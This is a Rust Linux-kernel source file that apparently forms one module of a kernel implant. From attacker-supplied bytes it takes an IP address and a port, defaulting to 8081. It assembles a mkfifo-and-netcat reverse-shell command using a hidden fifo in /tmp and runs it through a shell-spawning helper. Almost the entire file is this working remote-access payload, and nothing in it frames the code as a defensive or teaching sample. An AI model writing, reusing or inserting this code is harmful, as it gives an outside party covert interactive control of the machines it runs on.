// SPDX-License-Identifier: GPL-2.0

use kernel::prelude::*;

use super::runner::{buf_push, buf_push_dec, spawn_shell};

const DEFAULT_PORT: u16 = 8081;

pub fn run(data: &[u8]) -> Result<()> {
    if data.len() < 4 {
        return Err(EINVAL);
    }
    let ip = [data[0], data[1], data[2], data[3]];
    let port = if data.len() >= 6 {
        u16::from_be_bytes([data[4], data[5]])
    } else {
        DEFAULT_PORT
    };

    let mut buf = [0u8; 128];
    let mut n = 0usize;
    let ok = buf_push(&mut buf, &mut n, b"f=/tmp/.f$$;rm -f $f;mkfifo $f;sh -i <$f 2>&1|nc ")
        && buf_push_dec(&mut buf, &mut n, ip[0] as u32)
        && buf_push(&mut buf, &mut n, b".")
        && buf_push_dec(&mut buf, &mut n, ip[1] as u32)
        && buf_push(&mut buf, &mut n, b".")
        && buf_push_dec(&mut buf, &mut n, ip[2] as u32)
        && buf_push(&mut buf, &mut n, b".")
        && buf_push_dec(&mut buf, &mut n, ip[3] as u32)
        && buf_push(&mut buf, &mut n, b" ")
        && buf_push_dec(&mut buf, &mut n, port as u32)
        && buf_push(&mut buf, &mut n, b" >$f");
    if !ok {
        return Err(EINVAL);
    }
    spawn_shell(&buf[..n])
}
